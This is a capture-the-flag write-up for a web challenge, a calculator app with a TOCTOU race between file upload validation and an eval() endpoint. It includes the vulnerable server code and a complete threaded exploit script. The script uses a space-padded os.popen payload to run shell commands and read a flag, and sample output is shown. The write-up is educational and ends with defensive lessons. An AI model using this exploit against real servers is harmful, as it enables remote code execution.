# Super Sonic Kompiouteraqui - CTF Writeup

**Challenge Name:** Super Sonic Kompiouteraqui  
**Category:** Web  
**Difficulty:** Medium  
**Points:** 569  
**URL:** `http://challenges.huh.ctflib.eu:58961`

---

## TL;DR

A **race condition vulnerability** exists in the file upload endpoint where files are written to disk before validation. By padding a malicious Python payload with 1MB of allowed characters (spaces), we extend the validation time window, allowing us to execute arbitrary code via `eval()` in the `/calculate` endpoint before the file is deleted.

---

## Description

> I remastered the most necessary application of all time - the kompiouteraqui. Features a history functionality so you never lose your favorite calculations.

The challenge provides a calculator web application with file upload functionality for saving calculations.

---

## Initial Analysis / Recon

We are given the following files:

```
web-super-sonic-kompiouteraqui/
├── Dockerfile
├── app/
│   ├── app.py
│   ├── requirements.txt
│   ├── serve.sh
│   └── static/
│       └── index.html
```

### Examining the Core Application

The main vulnerability lies in `app.py`. Let's analyze the critical endpoints:

#### Upload Endpoint (`/upload`)

```python
@app.post("/upload", status_code=status.HTTP_201_CREATED)
def upload_calculation(file: UploadFile = File(...)):
    original_name = file.filename

    if not original_name.lower().endswith(".py"):
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail="Only .py files are allowed.",
        )

    target_path = get_calc_path(original_name)

    file_bytes = file.file.read()

    # [!] File written to disk FIRST
    with open(target_path, "wb") as f:
        f.write(file_bytes)

    try:
        content = file_bytes.decode("utf-8")
    except UnicodeDecodeError:
        target_path.unlink(missing_ok=True)
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail="File must be UTF-8 text.",
        )

    # [!] Validation happens AFTER writing
    if not is_valid_expression(content):
        target_path.unlink(missing_ok=True)
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail="File contains characters other than digits and + - * /",
        )

    return {
        "message": "File uploaded and validated.",
        "filename": original_name,
    }
```

**Key observation:** The file is written to disk (line 16-17) **before** content validation (line 30). If validation fails, the file is deleted, but there's a time window where the malicious file exists on disk.

#### Validation Function

```python
ALLOWED_CHARS = set("0123456789+-*/ \t\n\r")

def is_valid_expression(text: str) -> bool:
    return bool(text) and all(ch in ALLOWED_CHARS for ch in text)
```

The validation checks that **every character** in the file is one of: `0-9`, `+`, `-`, `*`, `/`, or whitespace characters (space, tab, newline, carriage return).

#### Calculate Endpoint (`/calculate`)

```python
@app.get("/calculate")
def calculate(
    filename: str = Query(..., description="Filename of the uploaded .py file"),
):
    target_path = get_calc_path(filename)

    if not target_path.exists():
        raise HTTPException(
            status_code=status.HTTP_404_NOT_FOUND,
            detail="File not found.",
        )

    content = target_path.read_text(encoding="utf-8")
    expression = content.strip()

    try:
        result = eval(expression)  # [!] DANGEROUS: eval() without re-validation
    except Exception as exc:
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail=f"Error evaluating expression: {exc}",
        )

    return JSONResponse({"expression": expression, "result": result})
```

**Critical vulnerability:** The `/calculate` endpoint reads the file and passes its contents directly to `eval()` **without re-validating the content**. This means if we can get a malicious file to exist on disk when `/calculate` is called, we achieve **Remote Code Execution (RCE)**.

### The Race Condition Window

The vulnerability chain is:
1. `/upload` writes file → (RACE WINDOW) → validation checks → file deleted on failure
2. If `/calculate` is called during the race window, it executes the unvalidated file

---

## The Solution (Step-by-Step)

### Step 1: Understanding the Attack Vector

For a successful race condition attack, we need:
- **Multiple upload threads** to continuously write malicious files
- **Multiple trigger threads** to constantly attempt to read and execute the file
- **A technique to widen the race window** since validation is typically very fast

### Step 2: Time Dilation Technique

The key insight is that `is_valid_expression()` uses `all(ch in ALLOWED_CHARS for ch in text)`, which **iterates through every character**. If we pad our payload with a massive amount of **allowed characters** (like spaces), we can significantly slow down the validation loop.

**Payload structure:**
```python
PADDING = " " * 1000000  # 1MB of spaces (allowed character)
COMMAND = "cat /opt/app/flag.txt"
PAYLOAD = PADDING + f"__import__('os').popen('{COMMAND}').read()"
```

Since Python's `eval()` ignores leading whitespace, the spaces won't affect code execution, but they **will** force the validation to iterate through 1 million characters before rejecting the file.

### Step 3: Building the Exploit

Our exploit uses multiple threads to maximize the probability of hitting the race window:

```python
import requests
import threading
import time
import sys

BASE_URL = "http://challenges.huh.ctflib.eu:58961"
FILENAME = "race.py"

# 1MB of padding with allowed characters
PADDING = " " * 1000000 
COMMAND = "cat /opt/app/flag.txt"
PAYLOAD = PADDING + f"__import__('os').popen('{COMMAND}').read()"

success = False
stop_event = threading.Event()

def uploader(session):
    """Continuously upload malicious files"""
    while not stop_event.is_set():
        try:
            files = {'file': (FILENAME, PAYLOAD)}
            session.post(f"{BASE_URL}/upload", files=files)
        except Exception:
            pass

def trigger(session):
    """Continuously attempt to execute the file"""
    while not stop_event.is_set():
        try:
            resp = session.get(f"{BASE_URL}/calculate", params={"filename": FILENAME})
            
            if resp.status_code == 200:
                data = resp.json()
                result = data.get("result", "")
                
                if result and "Error" not in str(result):
                    print(f"\n[!!!] WINNER! Payload Executed:")
                    print("-" * 40)
                    print(result)
                    print("-" * 40)
                    stop_event.set()
                    return
        except Exception:
            pass

# Spawn 5 uploaders and 5 triggers for maximum concurrency
sess = requests.Session()

for _ in range(5):
    threading.Thread(target=uploader, args=(sess,), daemon=True).start()

for _ in range(5):
    threading.Thread(target=trigger, args=(sess,), daemon=True).start()

while not stop_event.is_set():
    time.sleep(1)
```

### Step 4: Reconnaissance

First, we need to locate the flag file. We modify the command to enumerate the filesystem:

```python
COMMAND = "ls -la /"
```

**Result:** We discover the application is in `/opt/app/` and identify `flag.txt` in that directory.

### Step 5: Capturing the Flag

Update the payload to read the flag:

```python
COMMAND = "cat /opt/app/flag.txt"
```

Run the exploit:

```bash
$ python3 race.py
[+] Starting Time Dilation Race Attack on http://challenges.huh.ctflib.eu:58961
[+] Payload Size: 1000054 bytes (mostly padding)
[+] Spawning threads... (Ctrl+C to stop)
...............................

[!!!] WINNER! Payload Executed:
----------------------------------------
FLAG{br0ummm_r4c3_c0n71510_3v4l1071k0}
----------------------------------------
```

---

## The Flag

```
FLAG{br0ummm_r4c3_c0n71510_3v4l1071k0}
```

---

## Key Takeaways

1. **TOCTOU (Time-of-Check-Time-of-Use) vulnerabilities** can occur when validation happens after side effects (file write)
2. **Always validate input before** performing operations, not after
3. **Never use `eval()` on user-controlled input**, even if "validated"
4. Race conditions can be exploited by widening the attack window through **algorithmic complexity abuse** (forcing O(n) operations with large n)
5. Defense: Use atomic operations, validate before writing, and avoid dangerous functions like `eval()`

---

**Flag decoded:** `br0ummm_r4c3_c0n71510_3v4l1071k0` ≈ "vroom race condition evaluation" (Greek/leet speak blend)
